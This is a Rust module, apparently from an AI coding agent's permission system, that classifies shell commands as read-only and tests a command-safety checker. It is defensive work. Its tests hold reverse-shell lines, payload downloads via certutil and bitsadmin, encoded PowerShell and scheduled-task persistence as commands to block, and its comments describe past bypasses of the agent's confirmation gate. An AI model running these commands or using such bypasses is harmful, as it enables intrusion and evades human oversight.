//! # readonly.rs — 只读命令判定逻辑
//!
//! 判断给定命令是否为不改变系统或文件状态的纯读取操作，这类操作可以免弹窗确认。
//!
//! ## Key Exports
//! - `is_readonly_command()`: 跨平台判断命令是否为只读
//! - `is_readonly_git_args()`: git 子命令的只读判定（RunCommand 中 `git ...` 段的唯一口径）
//! - `is_readonly_command_windows()`: Windows 只读判定
//! - `is_readonly_command_unix()`: Unix 只读判定
//!
//! ## Dependencies
//! - Internal: `super::guards`, `super::lexer`, `super::regexes`
//! - External: `regex`

use super::guards::*;
use super::lexer;
use super::regexes::*;
use crate::infra::shell_dialect::ShellDialect;
use regex::Regex;
use std::path::PathBuf;
use std::sync::OnceLock;

/// 剥离命令开头连续的 PowerShell 赋值前缀（`$var =` / `$a = $b =`）。
///
/// 为什么允许剥：`$t = Test-NetConnection ...` 这类"变量捕获"本身不产生副作用，
/// 命令是否只读取决于**赋值右侧**。以前"见赋值一律非只读"把探活场景全部拦下了。
///
/// 为什么只剥**开头**：只有整条命令以赋值开头时，右侧才是唯一被执行体；
/// 命令中部出现的 `$x =`（多语句、脚本块、参数内部）语义不明，保持原判非只读，方向保守。
fn assignment_prefix_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)^\$\{?\w+\}?\s*=\s*").unwrap())
}

fn strip_assignment_prefixes(cmd: &str) -> String {
    let mut rest = cmd.trim_start().to_string();
    // 上限 8 层防止病态长串；正常写法 `$a = $b = cmd` 两层足够
    for _ in 0..8 {
        let stripped = assignment_prefix_re().replace(&rest, "").to_string();
        if stripped == rest {
            break;
        }
        rest = stripped.trim_start().to_string();
    }
    rest
}

/// 把一条命令行切成"会被真正执行的各段"。
///
/// 分隔符覆盖两种 shell 里"执行下一条命令"的全部写法：
/// 管道 `|`、语句分隔 `;`、逻辑 `&&` / `||`、Windows cmd 的顺序执行 `&`、以及换行。
///
/// **为什么必须切**：只读判定如果只看第一个 `|` 之前的部分，
/// `Get-ChildItem; Remove-Item x` 会被判成"只读命令"——既有的"只读免弹窗"、
/// 以及只读保护的"只放行只读命令"，都会被一个分号直接绕过。
///
/// 切分是**保守**的：引号里的 `;` 也会被切开（可能把一条只读命令判成非只读），
/// 但方向安全——宁可拦错，不可放过。
fn split_command_segments(cmd: &str) -> Vec<&str> {
    cmd.split(['|', ';', '&', '\n', '\r'])
        .map(str::trim)
        .filter(|segment| !segment.is_empty())
        .collect()
}

/// git 子命令的只读判定（**唯一口径**）。
///
/// （RunGitCommand 专用工具已退役，git 读写统一走 RunCommand）
/// 消费方：RunCommand 中 shell 命令里的 `git ...` 段 ——
/// 本模块与执行层第二道门共用这一份，避免"放行、拦截"口径分裂。
///
/// 三道关：
/// 1. **全局域标志**（子命令之前）不得命中 [`regexes::DANGEROUS_GIT_GLOBAL_FLAGS`]——
///    `-c` 能借 config 执行代码、`--git-dir` 能换掉整个判定基准；
/// 2. 第一个非选项词必须落在 [`READONLY_GIT_ARGS`] 白名单里；
/// 3. 参数里不能出现能把内容写到任意路径或借传输钩子执行代码的选项
///    （`--output=<file>` / `--exec` / `--upload-pack` / `--receive-pack`）。
///
/// 注意这是**白名单**：不在名单里的（`add` / `commit` / `restore` / `stash` / `apply`
/// / `branch` / `tag` / `remote` / `config` …）一律算非只读。
pub fn is_readonly_git_args(args: &[&str]) -> bool {
    // 第一道关：全局域（子命令之前的 token）危险标志。
    // take_while 到第一个非选项词为止，因此不影响子命令自己的选项（如 `git diff -c`）。
    // 短标志 `-C` 小写归一后并入 `-c`；粘连形态（-ccore.pager=sh / -C/path）同被前缀匹配覆盖。
    if args
        .iter()
        .take_while(|arg| arg.starts_with('-'))
        .any(|arg| {
            let lower = arg.to_lowercase();
            DANGEROUS_GIT_GLOBAL_FLAGS
                .iter()
                .any(|flag| lower.starts_with(flag))
        })
    {
        return false;
    }
    let Some(sub) = args
        .iter()
        .find(|arg| !arg.starts_with('-'))
        .map(|arg| arg.to_lowercase())
    else {
        return false;
    };
    if !READONLY_GIT_ARGS.iter().any(|allowed| *allowed == sub) {
        return false;
    }
    // 第三道关：`git log --output=x` / `git diff --output=x` 会写文件；
    // `--exec` 会执行命令；`--upload-pack` / `--receive-pack` 让 fetch/push/ls-remote
    // 借传输辅助程序执行任意代码（`git ls-remote --upload-pack=evil` 缝隙）。
    !args.iter().any(|arg| {
        let lower = arg.to_lowercase();
        lower.starts_with("--output")
            || lower.starts_with("--exec")
            || lower.starts_with("--upload-pack")
            || lower.starts_with("--receive-pack")
    })
}

/// PowerShell 别名归一（唯一口径）：`rm`/`del`/`erase`/`ri` → `remove-item`。
///
/// 消费 [`PS_ALIAS_TO_CANONICAL`]（单跳映射，照搬 Claude Code COMMON_ALIASES）。
/// 只影响 Windows 侧判定；bash 无固定别名语义，Unix 侧不做归一。
///
/// 只读判定的段循环在 `extract_command_name` 之后立刻调用本函数——
/// 执行层第二道门（execution.rs）与权限判定（policy_guard.rs）共用
/// `is_readonly_command`，归一因此对两道门同时生效，口径不会分裂。
pub fn normalize_ps_alias(name: &str) -> &str {
    let lower = name.to_lowercase();
    PS_ALIAS_TO_CANONICAL
        .iter()
        .find(|(alias, _)| *alias == lower)
        .map_or(name, |(_, canonical)| canonical)
}

/// - 管道中如果包含写操作 cmdlet 则不算只读
pub fn is_readonly_command_windows(cmd: &str) -> bool {
    // 安全约束：包含危险模式的不算只读
    if command_substitution_re().is_match(cmd) {
        return false;
    }
    // 赋值前缀剥离：`$t = Test-NetConnection ...` 按右侧判定（见 strip_assignment_prefixes）
    let cmd = &strip_assignment_prefixes(cmd);
    // 剥离后仍出现赋值模式 → 多语句/脚本块内赋值，语义不明，保守判非只读
    if Regex::new(r"(?i)\$\w+\s*=").unwrap().is_match(cmd) {
        return false;
    }
    // 输出重定向到文件（统一走 lexer::has_file_redirect 唯一口径）：
    // 引号内 `>` 不误伤、空设备（$null/NUL//dev/null）与 fd 复制（2>&1/1>&2）放行，
    // 且逐个检查所有重定向，防止 `> $null; ... > out.txt` 漏判。
    if lexer::has_file_redirect(&ShellDialect::PowerShell, cmd) {
        return false;
    }
    // Splatting
    if Regex::new(r"@\w+").unwrap().is_match(cmd) {
        return false;
    }
    // 脚本块一票否决（CC hasScriptBlocks 的对应物）：`{ }` 里的代码是**独立执行体**，
    // 上面所有名单都只检查"命令名"，管不到脚本块内部——
    // `where { Remove-Item x }` / `dir | ? { Remove-Item $_ }` 会借免问通道放行。
    // 代价：Where-Object 过滤、计算属性等合法脚本块用法从此弹卡（宁可拦错，不可放过）。
    if cmd.contains('{') {
        return false;
    }

    // 按命令分隔符切开，检查每一段
    for segment in split_command_segments(cmd) {
        let name = extract_command_name(segment);
        if name.is_empty() {
            continue;
        }
        // 别名归一（改造②）：rm/del/erase → remove-item、sleep → start-sleep……
        // git/gh/docker 是外部 exe，不在 PowerShell 别名表内，归一对它们是恒等变换。
        let name = normalize_ps_alias(&name);

        // 检查是否为只读 PowerShell cmdlet
        if READONLY_CMDLETS.contains(&name) {
            continue;
        }

        // 检查只读外部命令
        if name == "git" {
            // git 子命令检查：只读白名单判定（is_readonly_git_args 唯一口径）
            let git_args: Vec<&str> = segment.split_whitespace().skip(1).collect();
            if !is_readonly_git_args(&git_args) {
                return false;
            }
            continue;
        }

        if name == "gh" {
            let gh_sub = segment
                .split_whitespace()
                .nth(1)
                .unwrap_or("")
                .to_lowercase();
            // gh pr/issue 需要检查第三级子命令
            if gh_sub == "pr" || gh_sub == "issue" {
                let gh_action = segment
                    .split_whitespace()
                    .nth(2)
                    .unwrap_or("")
                    .to_lowercase();
                if !READONLY_GH_PR_ISSUE_ACTIONS.iter().any(|a| *a == gh_action) {
                    return false;
                }
            } else if !READONLY_GH_ARGS.iter().any(|a| *a == gh_sub) {
                return false;
            }
            continue;
        }

        if name == "docker" {
            let docker_sub = segment
                .split_whitespace()
                .nth(1)
                .unwrap_or("")
                .to_lowercase();
            if !READONLY_DOCKER_ARGS.iter().any(|a| *a == docker_sub) {
                return false;
            }
            continue;
        }

        // 检查 Windows 只读命令
        //
        // 必须是**整词**相等：原先这里是 `*c == name || name.starts_with(c)`，
        // 名单里的 `set` 于是把 `setx`（写用户环境变量）也判成了只读、免弹窗放行。
        if READONLY_WIN_COMMANDS.contains(&name) {
            continue;
        }

        // 未知命令 → 不是只读
        return false;
    }

    true
}

// --- 破坏性命令警告 ---

/// Unix 只读命令检测
pub fn is_readonly_command_unix(cmd: &str) -> bool {
    // 安全约束
    if command_substitution_re().is_match(cmd) {
        return false;
    }
    // 赋值前缀剥离：与 Windows 侧同口径（见 strip_assignment_prefixes）
    let cmd = &strip_assignment_prefixes(cmd);
    if Regex::new(r"\$\w+\s*=").unwrap().is_match(cmd) {
        return false;
    }
    // 输出重定向到文件（与 Windows 侧、execution.rs 共用 lexer::has_file_redirect 唯一口径）：
    // 引号内 `>`（如 `rg "=>"`）不误判；同时逐个校验全部重定向，防止 `2>/dev/null > out.txt` 漏判。
    let unix_dialect = ShellDialect::Bash {
        program: PathBuf::from("bash"),
        git_bash: cfg!(windows),
    };
    if lexer::has_file_redirect(&unix_dialect, cmd) {
        return false;
    }
    if Regex::new(r"@\w+").unwrap().is_match(cmd) {
        return false;
    }
    // 脚本块一票否决：与 Windows 侧同口径（`{ }` 是独立执行体，bash 的
    // 分组 `{ …; }` / awk 脚本同理），名单只查命令名管不到块内代码。
    if cmd.contains('{') {
        return false;
    }

    for segment in split_command_segments(cmd) {
        let name = extract_command_name(segment);
        if name.is_empty() {
            continue;
        }

        // git 子命令检查
        if name == "git" {
            let git_args: Vec<&str> = segment.split_whitespace().skip(1).collect();
            if !is_readonly_git_args(&git_args) {
                return false;
            }
            continue;
        }

        // gh 子命令检查
        if name == "gh" {
            let gh_sub = segment
                .split_whitespace()
                .nth(1)
                .unwrap_or("")
                .to_lowercase();
            if gh_sub == "pr" || gh_sub == "issue" {
                let gh_action = segment
                    .split_whitespace()
                    .nth(2)
                    .unwrap_or("")
                    .to_lowercase();
                if !READONLY_GH_PR_ISSUE_ACTIONS.iter().any(|a| *a == gh_action) {
                    return false;
                }
            } else if !READONLY_GH_ARGS.iter().any(|a| *a == gh_sub) {
                return false;
            }
            continue;
        }

        if READONLY_UNIX_COMMANDS.iter().any(|c| *c == name) {
            let args: Vec<&str> = segment.split_whitespace().skip(1).collect();
            if posix_args_are_readonly(&name, &args) {
                continue;
            }
            return false;
        }

        return false;
    }
    true
}

/// POSIX 只读名单里"名字只读、参数可写"的命令，按参数二次判定。
///
/// 名单按命令名维护，但下列命令的写盘能力藏在参数里：`sed -i`、`tee file`、
/// `find -delete`、`curl -o`……只看命令名会把它们全部判成"只读、免弹窗"。
/// 这套判定在 Unix 主机上一直生效，但 Git Bash 模式让它在 Windows 上
/// 第一次面对真实用户环境，必须收紧到参数级。
fn posix_args_are_readonly(name: &str, args: &[&str]) -> bool {
    // 是否出现某个精确参数
    let has = |needle: &str| args.contains(&needle);
    match name {
        // 执行任意命令 / 默认落盘：永不只读（zip 创建或更新压缩包必然写盘）
        "xargs" | "wget" | "zip" => false,
        // unzip 仅纯列表/完整性校验模式只读，禁止解压写盘（含 -d 指定输出目录）
        "unzip" => {
            let has_readonly_flag = args.iter().any(|arg| {
                matches!(*arg, "-l" | "-t" | "-Z")
                    || (arg.starts_with('-')
                        && !arg.starts_with("--")
                        && (arg.contains('l') || arg.contains('t') || arg.contains('Z')))
            });
            let has_extract_target = args.iter().any(|arg| *arg == "-d" || arg.starts_with("-d"));
            has_readonly_flag && !has_extract_target
        }
        // awk：禁止通过 -f / --file 加载外部脚本（可绕过 `{` 拦截执行写文件或 system()）
        "awk" => !args.iter().any(|arg| {
            *arg == "-f"
                || arg.starts_with("--file")
                || (arg.starts_with("-f") && !arg.starts_with("--") && arg.len() > 2)
        }),
        // sed：禁止就地编辑（-i）、外部脚本（-f）以及脚本中的 w 写文件指令
        "sed" => {
            let has_mutating_flag = args.iter().any(|arg| {
                arg.starts_with("--in-place")
                    || arg.starts_with("--file")
                    || *arg == "-f"
                    || (arg.starts_with('-')
                        && !arg.starts_with("--")
                        && (arg.contains('i') || arg.contains('f')))
            });
            // `args` 是按空白切开的，`'1w /tmp/out.txt'` 会被拆成 `'1w` 与 `/tmp/out.txt'` 两段，
            // 因此需还原拼接后再检查 sed 的 w 写文件指令（如 `1w out`、`;w out`、`s/a/b/w out`）
            let joined = args.join(" ");
            let has_write_cmd = Regex::new(r#"(^|[0-9$/;\s'"])w(\s+\S|/)"#)
                .unwrap()
                .is_match(&joined);
            !has_mutating_flag && !has_write_cmd
        }
        // tee 只有"纯选项"形态才只读；一旦有文件操作数就在写盘
        "tee" => !args.iter().any(|arg| !arg.starts_with('-')),
        // find 的删除 / 执行 / 写文件动作
        "find" => !args.iter().any(|arg| {
            matches!(
                *arg,
                "-delete" | "-exec" | "-execdir" | "-ok" | "-okdir" | "-fls"
            ) || arg.starts_with("-fprint")
        }),
        // curl 的落盘、写头/cookie/trace 文件与上传开关
        "curl" => !args.iter().any(|arg| {
            matches!(
                *arg,
                "-o" | "-O"
                    | "-T"
                    | "-D"
                    | "-c"
                    | "--output"
                    | "--remote-name"
                    | "--remote-name-all"
                    | "--upload-file"
                    | "--dump-header"
                    | "--cookie-jar"
                    | "--trace"
                    | "--trace-ascii"
            ) || arg.starts_with("--output=")
                || arg.starts_with("--remote-name=")
                || arg.starts_with("--upload-file=")
                || arg.starts_with("--dump-header=")
                || arg.starts_with("--cookie-jar=")
                || arg.starts_with("--trace=")
                || arg.starts_with("--trace-ascii=")
                || (arg.starts_with("-o") && !arg.starts_with("--") && arg.len() > 2)
                || (arg.starts_with("-D") && !arg.starts_with("--") && arg.len() > 2)
                || (arg.starts_with("-c") && !arg.starts_with("--") && arg.len() > 2)
        }),
        // sort -o / --output 会写文件
        "sort" => !args.iter().any(|arg| {
            *arg == "-o"
                || arg.starts_with("--output")
                || (arg.starts_with("-o") && !arg.starts_with("--") && arg.len() > 2)
        }),
        // uniq 第二个操作数是输出文件
        "uniq" => args.iter().filter(|arg| !arg.starts_with('-')).count() <= 1,
        // env 后面跟命令就会执行该命令（env VAR=1 rm x）
        "env" => !args
            .iter()
            .any(|arg| !arg.starts_with('-') && !arg.contains('=')),
        // tar 只有纯列表模式只读（-t 且不含 c/x/r/u）
        "tar" => args.iter().any(|arg| {
            *arg == "--list"
                || (arg.starts_with('-')
                    && !arg.starts_with("--")
                    && arg.contains('t')
                    && !arg.contains('c')
                    && !arg.contains('x')
                    && !arg.contains('r')
                    && !arg.contains('u'))
        }),
        // gzip/gunzip 只有列目录与完整性测试只读
        "gzip" | "gunzip" => has("-l") || has("--list") || has("-t") || has("--test"),
        _ => true,
    }
}

// --- 主入口 ---

/// 主入口：按**当前执行方言**分派只读判定。
///
/// 为什么不再看操作系统：Windows 上可以配置 Git Bash 执行模式，
/// 那时命令是 POSIX 语义，用 PowerShell 的 cmdlet 名单判定会全错。
pub fn is_readonly_command(cmd: &str) -> bool {
    is_readonly_command_for(&crate::infra::shell_dialect::current(), cmd)
}

/// 显式指定方言的只读判定（供测试与需要固定口径的调用点使用）。
pub fn is_readonly_command_for(
    dialect: &crate::infra::shell_dialect::ShellDialect,
    cmd: &str,
) -> bool {
    if dialect.is_bash() {
        is_readonly_command_unix(cmd)
    } else {
        is_readonly_command_windows(cmd)
    }
}

#[cfg(test)]
mod tests {
    use super::super::security::{check_command_safety, get_destructive_warning, SafetyResult};
    use super::*;

    // --- 基础检查 ---

    #[test]
    pub fn test_empty_command() {
        assert_eq!(
            check_command_safety(""),
            SafetyResult::Block("命令为空。".to_string())
        );
        assert_eq!(
            check_command_safety("   "),
            SafetyResult::Block("命令为空。".to_string())
        );
    }

    #[test]
    pub fn test_safe_commands() {
        assert_eq!(check_command_safety("dir"), SafetyResult::Safe);
        assert_eq!(check_command_safety("Get-ChildItem"), SafetyResult::Safe);
        assert_eq!(check_command_safety("echo hello"), SafetyResult::Safe);
        assert_eq!(check_command_safety("git status"), SafetyResult::Safe);
        assert_eq!(check_command_safety("cargo check"), SafetyResult::Safe);
        assert_eq!(check_command_safety("npm install"), SafetyResult::Safe);
    }

    #[test]
    pub fn test_reverse_shell_blocked() {
        assert!(matches!(
            check_command_safety("bash -i >& /dev/tcp/1.2.3.4/80"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("mkfifo /tmp/f"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("nc -e /bin/sh 1.2.3.4 80"),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_base64_blocked() {
        assert!(matches!(
            check_command_safety("echo 'aGVsbG8=' | base64 -d"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("[Convert]::FromBase64String('aGVsbG8=')"),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_iex_blocked() {
        assert!(matches!(
            check_command_safety("Invoke-Expression 'Get-Process'"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("iex 'Get-Process'"),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_web_request_blocked() {
        assert!(matches!(
            check_command_safety("Invoke-WebRequest http://example.com"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("wget http://example.com"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("curl http://example.com"),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_start_process_blocked() {
        assert!(matches!(
            check_command_safety("Start-Process notepad"),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_net_webclient_blocked() {
        assert!(matches!(
            check_command_safety("(New-Object Net.WebClient).DownloadString('http://x')"),
            SafetyResult::Block(_)
        ));
    }

    // --- 新增：PowerShell 深度安全检查 ---

    #[test]
    pub fn test_encoded_command_blocked() {
        assert!(matches!(
            check_command_safety("powershell -EncodedCommand SGVsbG8="),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("pwsh -enc SGVsbG8="),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_download_utilities_blocked() {
        assert!(matches!(
            check_command_safety("certutil -urlcache -split -f http://x/payload.exe"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("bitsadmin /transfer job http://x/payload.exe C:\\temp\\p.exe"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("Start-BitsTransfer -Source http://x/file -Destination C:\\temp"),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_com_object_blocked() {
        assert!(matches!(
            check_command_safety("New-Object -ComObject WScript.Shell"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("New-Object -ComObject Shell.Application"),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_scheduled_task_blocked() {
        assert!(matches!(check_command_safety("Register-ScheduledTask -TaskName 'Updater' -Action (New-ScheduledTaskAction -Execute 'cmd.exe')"), SafetyResult::Block(_)));
        assert!(matches!(
            check_command_safety("schtasks /create /tn 'Updater' /tr 'cmd.exe' /sc daily"),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_runas_blocked() {
        assert!(matches!(
            check_command_safety("Start-Process powershell -Verb RunAs"),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_wmi_invoke_blocked() {
        assert!(matches!(
            check_command_safety(
                "Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd.exe'"
            ),
            SafetyResult::Block(_)
        ));
        assert!(matches!(check_command_safety("Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='cmd.exe'}"), SafetyResult::Block(_)));
    }

    #[test]
    pub fn test_unc_path_blocked() {
        assert!(matches!(
            check_command_safety("dir \\\\server\\share"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("copy \\\\192.168.1.1\\share\\file.txt C:\\"),
            SafetyResult::Block(_)
        ));
    }

    // --- 新增：Warn 类检查 ---

    #[test]
    pub fn test_long_running_warned() {
        assert!(matches!(
            check_command_safety("npm run dev"),
            SafetyResult::Warn(_)
        ));
        assert!(matches!(
            check_command_safety("pnpm dev"),
            SafetyResult::Warn(_)
        ));
        assert!(matches!(
            check_command_safety("vite"),
            SafetyResult::Warn(_)
        ));
        assert!(matches!(
            check_command_safety("flask run"),
            SafetyResult::Warn(_)
        ));
        // 补充：带前缀选项/路径/环境变量/链式段首的长周期命令仍应警示
        for cmd in [
            "npm start",
            "pnpm --dir web dev",
            "yarn dev",
            "vite --port 5173",
            "./node_modules/.bin/vite",
            "npx vite",
            "pnpm exec vite",
            "vue-cli-service serve",
            "python manage.py runserver",
            "uvicorn main:app --reload",
            "npx serve dist",
            "http-server dist",
            "npm install && npm run dev",
        ] {
            assert!(
                matches!(check_command_safety(cmd), SafetyResult::Warn(_)),
                "段首长周期开发服务器应警示：{cmd}"
            );
        }
    }

    #[test]
    pub fn test_long_running_ignores_non_head_arguments() {
        // 仅出现在路径、字符串参数、提交信息中，或一次性 build/版本查询，不应触发长周期警示
        for cmd in [
            r#"node -e "const fs=require('fs');console.log(['node_modules/vite','vite'])""#,
            "cat vite.config.ts",
            "git diff vite.config.ts",
            r#"rg "npm run dev" README.md"#,
            r#"git commit -m "docs: update vite and flask run guide""#,
            "vite build",
            "vite --version",
            "uvicorn --version",
        ] {
            assert_eq!(
                check_long_running(cmd),
                None,
                "非段首长周期命令不应误警示：{cmd}"
            );
        }
    }

    #[test]
    pub fn test_sleep_warned() {
        assert!(matches!(
            check_command_safety("sleep 5"),
            SafetyResult::Warn(_)
        ));
        assert!(matches!(
            check_command_safety("Start-Sleep 5"),
            SafetyResult::Warn(_)
        ));
    }

    #[test]
    pub fn test_node_modules_warned() {
        assert!(matches!(
            check_command_safety("dir node_modules"),
            SafetyResult::Warn(_)
        ));
        assert!(matches!(
            check_command_safety("ls node_modules"),
            SafetyResult::Warn(_)
        ));
    }

    #[test]
    pub fn test_control_chars_blocked() {
        assert!(matches!(
            check_command_safety("echo\x00test"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("echo\x07test"),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_dangerous_variables_blocked() {
        assert!(matches!(
            check_command_safety("echo $RANDOM"),
            SafetyResult::Block(_)
        ));
        assert!(matches!(
            check_command_safety("echo $PPID"),
            SafetyResult::Block(_)
        ));
    }

    #[test]
    pub fn test_module_loading_warned() {
        assert!(matches!(
            check_command_safety("Import-Module ActiveDirectory"),
            SafetyResult::Warn(_)
        ));
        assert!(matches!(
            check_command_safety("Install-Module -Name Az"),
            SafetyResult::Warn(_)
        ));
    }

    #[test]
    pub fn test_dotnet_method_warned() {
        assert!(matches!(
            check_command_safety("[System.IO.File]::ReadAllText('C:\\test.txt')"),
            SafetyResult::Warn(_)
        ));
    }

    #[test]
    pub fn test_alias_manipulation_warned() {
        assert!(matches!(
            check_command_safety("Set-Alias -Name ls -Value Get-ChildItem"),
            SafetyResult::Warn(_)
        ));
    }

    // --- 只读命令检测 ---

    #[test]
    pub fn test_readonly_cmdlets() {
        assert!(is_readonly_command("Get-ChildItem"));
        assert!(is_readonly_command("dir"));
        assert!(is_readonly_command("Get-Content file.txt"));
        assert!(is_readonly_command("type file.txt"));
        assert!(is_readonly_command("Select-String 'pattern' file.txt"));
        assert!(is_readonly_command("Get-Process"));
        assert!(is_readonly_command("Test-Path C:\\temp"));
        assert!(is_readonly_command("Get-Date"));
        assert!(is_readonly_command("whoami"));
        assert!(is_readonly_command("hostname"));
        assert!(is_readonly_command("ipconfig"));
        assert!(is_readonly_command("systeminfo"));
    }

    #[test]
    pub fn test_readonly_git() {
        assert!(is_readonly_command("git status"));
        assert!(is_readonly_command("git diff"));
        assert!(is_readonly_command("git log --oneline -10"));
        assert!(is_readonly_command("git show HEAD"));
        assert!(!is_readonly_command("git push"));
        assert!(!is_readonly_command("git commit -m 'test'"));
        assert!(!is_readonly_command("git reset --hard"));
    }

    #[test]
    pub fn test_readonly_gh() {
        assert!(is_readonly_command("gh pr list"));
        assert!(is_readonly_command("gh issue view 123"));
        assert!(!is_readonly_command("gh pr create"));
    }

    #[test]
    pub fn test_readonly_docker() {
        assert!(is_readonly_command("docker ps"));
        assert!(is_readonly_command("docker images"));
        assert!(is_readonly_command("docker logs container_id"));
        assert!(!is_readonly_command("docker run ubuntu"));
        assert!(!is_readonly_command("docker rm container_id"));
    }

    #[test]
    pub fn test_not_readonly_with_substitution() {
        assert!(!is_readonly_command("Get-Content $(Get-Item file.txt)"));
        // 赋值右侧是写操作 → 仍然非只读
        assert!(!is_readonly_command("$x = Stop-Process -Name foo"));
        assert!(!is_readonly_command("Get-Process > output.txt"));
    }

    #[test]
    pub fn test_assignment_capture_of_readonly_is_readonly() {
        // A2：变量捕获（$t = ...）本身无副作用，右侧只读 → 整条只读
        assert!(is_readonly_command(
            "$t = Test-NetConnection localhost -Port 3000"
        ));
        // 脚本块一票否决后，右侧带 `{ }` 过滤的捕获不再免问（`Where-Object {…}` 弹卡）
        assert!(!is_readonly_command(
            "$conns = Get-NetTCPConnection -LocalPort 3000 | Where-Object {$_.State -eq 'Listen'}"
        ));
        assert!(is_readonly_command("$x = $y = Get-Process"));
        assert!(is_readonly_command(
            "Test-NetConnection localhost -Port 3000"
        ));
        assert!(is_readonly_command("Start-Sleep -Seconds 2"));
        assert!(is_readonly_command("ping 127.0.0.1"));

        // 捕获 + 后续写操作 / 多语句 / 右侧写操作 → 仍拦
        assert!(!is_readonly_command("$x = Get-Process; Remove-Item y"));
        assert!(!is_readonly_command("Get-Process; $x = 1"));
        assert!(!is_readonly_command("$x = Remove-Item y"));
        // 命令中部出现赋值（非开头前缀）→ 保守判非只读
        assert!(!is_readonly_command(
            "Get-Process | ForEach-Object { $a = 1 }"
        ));
    }

    #[test]
    pub fn test_readonly_pipeline() {
        // 脚本块一票否决：`Where-Object {…}` 过滤从此弹卡（名单只查命令名，管不到块内代码）
        assert!(!is_readonly_command(
            "Get-Process | Where-Object {$_.CPU -gt 100}"
        ));
        assert!(is_readonly_command("dir | Sort-Object Name"));
        assert!(!is_readonly_command("Get-Process | Stop-Process"));
    }

    #[test]
    pub fn test_command_chaining_is_not_readonly() {
        // 分隔符以前只切了 `|`：`Get-ChildItem; Remove-Item x` 会被判成"只读命令"，
        // 于是既有的"只读免弹窗"和只读保护都能被一个分号绕过。
        assert!(!is_readonly_command("Get-ChildItem; Remove-Item x"));
        assert!(!is_readonly_command("dir && del foo.txt"));
        assert!(!is_readonly_command("dir || Remove-Item -Recurse ."));
        assert!(!is_readonly_command("Get-Process\ndel foo.txt"));
    }

    #[test]
    pub fn test_readonly_command_name_matches_whole_word_only() {
        // 名单里的 `set` 曾经靠前缀匹配把 `setx` 也带成只读（setx 会写用户环境变量）
        assert!(!is_readonly_command("setx PATH evil"));
        assert!(!is_readonly_command("set FOO=bar"));
        assert!(!is_readonly_command("label D: MyDisk"));
        assert!(!is_readonly_command("schtasks /create /tn x /tr y"));
    }

    #[test]
    pub fn test_readonly_git_args_is_a_whitelist() {
        // 这些以前全是"黑名单漏网"：`git restore .` / `stash` / `apply` 能直接丢掉未提交的改动
        let non_readonly: &[&[&str]] = &[
            &["restore", "."],
            &["stash"],
            &["apply", "x.patch"],
            &["add", "-A"],
            &["rm", "-r", "src"],
            &["branch", "-D", "main"],
            &["tag", "-d", "v1"],
            &["remote", "add", "origin", "url"],
            &["config", "user.name", "x"],
            &["clean", "-fd"],
            &["checkout", "."],
            &["push"],
            &["commit", "-m", "x"],
        ];
        for args in non_readonly {
            assert!(!is_readonly_git_args(args), "{:?} 不该被判只读", args);
        }

        assert!(is_readonly_git_args(&["status"]));
        assert!(is_readonly_git_args(&["log", "--oneline", "-10"]));
        assert!(is_readonly_git_args(&["diff", "--stat"]));
        // 能把内容写到任意路径的选项
        assert!(!is_readonly_git_args(&["log", "--output=foo.txt"]));
    }

    #[test]
    pub fn test_dangerous_git_global_flags() {
        // 第一道关：全局域危险标志（子命令之前）——借 config/传输辅助程序执行代码、
        // 换掉判定基准、或制造"值被误当子命令"的解析差分
        for args in [
            &["-c", "core.fsmonitor=x", "status"][..],
            &["-ccore.pager=sh", "status"][..], // 短标志粘连形态
            &["-C", "/tmp", "log"][..],         // -C（大写，小写归一后命中 -c）
            &["-C/tmp", "log"][..],             // -C 粘连形态
            &["--git-dir", "/tmp/x", "status"][..],
            &["--git-dir=/tmp/x", "status"][..], // 等号 attached 形态
            &["--work-tree=/tmp/x", "status"][..],
            &["--namespace", "x", "log"][..],
            &["--shallow-file=/tmp/x", "log"][..],
            &["--attr-source", "HEAD~10", "log", "status"][..], // 解析差分
            &["--exec-path=/tmp/x", "version"][..],
        ] {
            assert!(
                !is_readonly_git_args(args),
                "{:?} 含危险全局标志，不该被判只读",
                args
            );
        }
        // 第三道关扩充：传输辅助程序选项——借 fetch/ls-remote/push 执行任意代码
        assert!(!is_readonly_git_args(&["ls-remote", "--upload-pack=evil"]));
        assert!(!is_readonly_git_args(&[
            "ls-remote",
            "--upload-pack",
            "evil"
        ]));
        assert!(!is_readonly_git_args(&["log", "--receive-pack=evil"]));

        // 不误伤：全局域扫描只看子命令之前的 token，子命令自己的选项不受影响
        assert!(is_readonly_git_args(&["diff", "-c"])); // diff 的合并 diff 输出格式
        assert!(is_readonly_git_args(&["log", "-n", "5"])); // -n 是 log 的计数选项
        assert!(is_readonly_git_args(&["ls-remote"]));
        assert!(is_readonly_git_args(&["log", "--oneline", "--color"]));
    }

    // --- 改造②：PowerShell 别名归一 ---

    #[test]
    pub fn test_ps_alias_normalization() {
